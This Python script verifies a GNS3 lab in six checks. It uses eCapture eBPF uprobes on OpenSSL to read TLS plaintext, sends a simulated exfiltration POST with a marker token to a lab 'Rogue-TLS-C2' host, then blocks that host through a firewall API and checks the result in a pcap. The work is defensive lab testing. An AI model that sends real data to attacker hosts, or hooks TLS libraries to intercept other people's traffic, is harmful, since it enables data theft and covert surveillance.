#!/usr/bin/env python3
"""End-to-end 6-check verification for gojue/ecapture v2.12.2 Zero-CA eBPF TLS Inspection & Containment Lab."""
import json
import os
import pathlib
import struct
import subprocess
import sys
import time
import urllib.request

GNS3_SERVER = os.environ.get("GNS3_SERVER", "http://127.0.0.1:3080").rstrip("/")
PROJECT_NAME = os.environ.get(
    "GNS3_PROJECT", "ag-demo-ecapture-ebpf-tls-plaintext-exfil-inspection-lab"
)
API_KEY = os.environ.get("ECAPTURE_LAB_API_KEY", "ecapture-dlp-block-key")
SECRET_MARKER = "EXFIL_TOKEN_9842_CUSTOMER_LEDGER"
DEMO_ROOT = pathlib.Path(__file__).resolve().parent.parent
CAPTURES_DIR = DEMO_ROOT / "captures"
CAPTURES_DIR.mkdir(parents=True, exist_ok=True)


def api(method: str, path: str, body=None):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(
        f"{GNS3_SERVER}{path}",
        data=data,
        method=method,
        headers={"Content-Type": "application/json"} if data else {},
    )
    with urllib.request.urlopen(req, timeout=30) as resp:
        raw = resp.read()
        return json.loads(raw.decode()) if raw else {}


def dexec(cid: str, cmd: str, check: bool = True) -> str:
    res = subprocess.run(["docker", "exec", cid, "sh", "-c", cmd], capture_output=True, text=True)
    if check and res.returncode != 0:
        raise RuntimeError(f"docker exec failed ({res.returncode}): {res.stderr or res.stdout}")
    return (res.stdout + res.stderr).strip()


def curl_https(cid: str, url: str, data: str | None = None, headers: list[str] | None = None, timeout: int = 3) -> tuple[int, str]:
    cmd = ["docker", "exec", cid, "curl", "-skS", "-m", str(timeout), "-w", "\n%{http_code}"]
    for h in (headers or []):
        cmd += ["-H", h]
    if data is not None:
        cmd += ["-X", "POST", "-d", data]
    cmd.append(url)
    res = subprocess.run(cmd, capture_output=True, text=True)
    if res.returncode != 0:
        return 0, res.stderr.strip()
    lines = res.stdout.strip().splitlines()
    return int(lines[-1]), "\n".join(lines[:-1])


def analyze_pcap(pcap_path: pathlib.Path, secret: str) -> dict:
    raw = pcap_path.read_bytes()
    secret_in_wire = secret.encode() in raw
    if len(raw) < 24:
        return {"packets": 0, "tls_443": 0, "wan_pkts": 0, "secret_in_wire": secret_in_wire}
    magic = struct.unpack("<I", raw[:4])[0]
    endian = "<" if magic == 0xA1B2C3D4 else ">"
    off = 24
    pkts = tls = wan = 0
    while off + 16 <= len(raw):
        _, _, incl_len, _ = struct.unpack(endian + "IIII", raw[off : off + 16])
        off += 16
        pkt = raw[off : off + incl_len]
        off += incl_len
        pkts += 1
        if len(pkt) < 34 or struct.unpack("!H", pkt[12:14])[0] != 0x0800:
            continue
        ihl = (pkt[14] & 0x0F) * 4
        proto = pkt[23]
        for ip in (".".join(str(b) for b in pkt[26:30]), ".".join(str(b) for b in pkt[30:34])):
            if not (ip.startswith("10.") or ip.startswith("224.") or ip.startswith("255.")):
                wan += 1
        if proto == 6 and len(pkt) >= 14 + ihl + 4:
            sport, dport = struct.unpack("!HH", pkt[14 + ihl : 14 + ihl + 4])
            if 443 in (sport, dport):
                tls += 1
    return {"packets": pkts, "tls_443": tls, "wan_pkts": wan, "secret_in_wire": secret_in_wire}


def main():
    proj = next((p for p in api("GET", "/v2/projects") if p["name"] == PROJECT_NAME), None)
    if not proj:
        sys.exit(f"ERROR: Project {PROJECT_NAME} not found.")
    pid = proj["project_id"]
    nodes_list = api("GET", f"/v2/projects/{pid}/nodes")
    nodes = {n["name"]: n["properties"].get("container_id") for n in nodes_list}
    node_ids = {n["name"]: n["node_id"] for n in nodes_list}
    links = api("GET", f"/v2/projects/{pid}/links")

    cap_link = next(
        (lk for lk in links if {ep["node_id"] for ep in lk["nodes"]} == {node_ids["App-Client-eCapture"], node_ids["Edge-Firewall-FRR"]}),
        None,
    )
    assert cap_link is not None, "Could not locate Workload uplink"

    lines = []
    def log(msg: str):
        print(msg, flush=True)
        lines.append(msg)

    log("=== gojue/ecapture v2.12.2 Zero-CA eBPF TLS Plaintext Inspection & Containment Verification ===")
    cap_resp = api("POST", f"/v2/projects/{pid}/links/{cap_link['link_id']}/start_capture", {
        "capture_file_name": "ecapture-tls-wire.pcap",
        "data_link_type": "DLT_EN10MB",
    })
    pcap_filename = cap_resp.get("capture_file_path", "").split("/")[-1] or "ecapture-tls-wire.pcap"

    checks_passed = 0
    client_cid = nodes["App-Client-eCapture"]
    try:
        # CHECK 1: Start gojue/ecapture v2.12.2 eBPF uprobes on OpenSSL 3.0 (libssl.so.3) — zero MITM/CA!
        dexec(client_cid, "pkill -x ecapture 2>/dev/null || true; rm -f /var/log/ecapture-tls.log /var/log/ecapture-err.log", check=False)
        dexec(
            client_cid,
            "nohup /usr/local/bin/ecapture tls --model text --text-source hook "
            "--libssl /usr/lib/x86_64-linux-gnu/libssl.so.3 "
            ">/var/log/ecapture-tls.log 2>/var/log/ecapture-err.log &",
        )
        time.sleep(3.5)
        pid_check = dexec(client_cid, "pgrep -x ecapture || true", check=False)
        assert pid_check, f"eCapture failed to stay running:\n{dexec(client_cid, 'cat /var/log/ecapture-err.log /var/log/ecapture-tls.log', check=False)}"
        log(f"[PASS] Check 1: gojue/ecapture v2.12.2 attached eBPF uprobes to Ubuntu 24.04 libssl.so.3 (PID {pid_check.splitlines()[0]}) with ZERO MITM proxy or CA installed.")
        checks_passed += 1

        # CHECK 2: Send real TLS 1.3 HTTPS traffic to Trusted API & encrypted exfil POST to Rogue-TLS-C2
        st_tr, body_tr = curl_https(client_cid, "https://10.182.20.10/health")
        st_ex, body_ex = curl_https(
            client_cid,
            "https://10.182.30.10/exfil",
            data=json.dumps({"leak_marker": SECRET_MARKER, "records": 420}),
            headers=["Content-Type: application/json", f"X-DLP-Tag: {SECRET_MARKER}"],
        )
        assert st_tr == 200 and st_ex == 200, f"Baseline HTTPS failed: trusted={st_tr} rogue={st_ex}"
        time.sleep(1.5)
        log("[PASS] Check 2: Baseline end-to-end HTTPS (TLS) succeeded to Trusted-TLS-API (200 OK) and simulated exfil POST reached Rogue-TLS-C2 (200 OK).")
        checks_passed += 1

        # CHECK 3: Prove eCapture decoded plaintext HTTPS exfiltration marker straight from OpenSSL RAM!
        ecap_log = dexec(client_cid, "cat /var/log/ecapture-tls.log /var/log/ecapture-err.log", check=False)
        (CAPTURES_DIR / "ecapture-decrypted-tls.log").write_text(ecap_log + "\n")
        assert SECRET_MARKER in ecap_log and "/exfil" in ecap_log, f"eCapture missed plaintext exfil marker:\n{ecap_log[-1500:]}"
        log(f"[PASS] Check 3: gojue/ecapture decoded encrypted HTTPS POST /exfil & secret marker '{SECRET_MARKER}' in plaintext straight from libssl.so.3 eBPF uprobes!")
        checks_passed += 1

        # CHECK 4: Authenticated Firewall Containment API (401 without X-API-Key -> 200 with key)
        st_u, _ = curl_https(client_cid, "http://10.182.10.1:9000/block", data=json.dumps({"dst_ip": "10.182.30.10"}), headers=["Content-Type: application/json"])
        st_a, b_a = curl_https(
            client_cid,
            "http://10.182.10.1:9000/block",
            data=json.dumps({"dst_ip": "10.182.30.10", "reason": "ecapture-ebpf-tls-dlp-exfil"}),
            headers=["Content-Type: application/json", f"X-API-Key: {API_KEY}"],
        )
        assert st_u == 401 and st_a == 200 and "blocked_tls_exfil" in b_a, f"Auth FW API failed: {st_u} / {st_a} {b_a}"
        log("[PASS] Check 4: Edge-Firewall Policy API enforced auth (401 without X-API-Key -> 200 with token) and installed iptables-nft DROP toward Rogue-TLS-C2 (10.182.30.10).")
        checks_passed += 1

        # CHECK 5: Surgical Containment Verification (Rogue-TLS-C2 BLOCKED, Trusted-TLS-API STILL 200 OK!)
        st_ex_post, _ = curl_https(client_cid, "https://10.182.30.10/exfil", data="retry-after-block", timeout=2)
        st_tr_post, _ = curl_https(client_cid, "https://10.182.20.10/health", timeout=2)
        assert st_ex_post == 0, f"Rogue-TLS-C2 STILL reachable after block: {st_ex_post}"
        assert st_tr_post == 200, f"Trusted-TLS-API lost reachability after block: {st_tr_post}"
        log("[PASS] Check 5: Surgical containment verified — Rogue-TLS-C2 (:443) 100% DROPPED while Trusted-TLS-API (:443) remained 200 OK!")
        checks_passed += 1
    finally:
        dexec(client_cid, "pkill -x ecapture 2>/dev/null || true", check=False)
        curl_https(client_cid, "http://10.182.10.1:9000/release", data=json.dumps({"dst_ip": "10.182.30.10"}), headers=["Content-Type: application/json", f"X-API-Key: {API_KEY}"])
        api("POST", f"/v2/projects/{pid}/links/{cap_link['link_id']}/stop_capture")
        time.sleep(1)

    # CHECK 6: Live Wire PCAP Proof — Encrypted TLS 443 packets on wire, ZERO plaintext secret in wire PCAP, ZERO WAN leaks!
    pcap_url = f"{GNS3_SERVER}/v2/projects/{pid}/files/project-files/captures/{pcap_filename}"
    pcap_dst = CAPTURES_DIR / "ecapture-tls-wire.pcap"
    with urllib.request.urlopen(pcap_url, timeout=30) as resp:
        pcap_dst.write_bytes(resp.read())
    stats = analyze_pcap(pcap_dst, SECRET_MARKER)
    assert stats["packets"] >= 30 and stats["tls_443"] >= 20 and not stats["secret_in_wire"] and stats["wan_pkts"] == 0, f"Unexpected PCAP: {stats}"
    log(
        f"[PASS] Check 6: Live wire PCAP proved encryption intact ({pcap_dst.stat().st_size} bytes, "
        f"{stats['packets']} pkts: tls_443={stats['tls_443']}, secret_visible_on_wire={stats['secret_in_wire']}, wan_pkts={stats['wan_pkts']}) — invisible on wire, caught in plaintext by eCapture!"
    )
    checks_passed += 1

    log(f"=== SUMMARY: {checks_passed}/6 CHECKS PASSED ===")
    (CAPTURES_DIR / "verify-output.txt").write_text("\n".join(lines) + "\n")
    sys.exit(0 if checks_passed == 6 else 1)


if __name__ == "__main__":
    main()
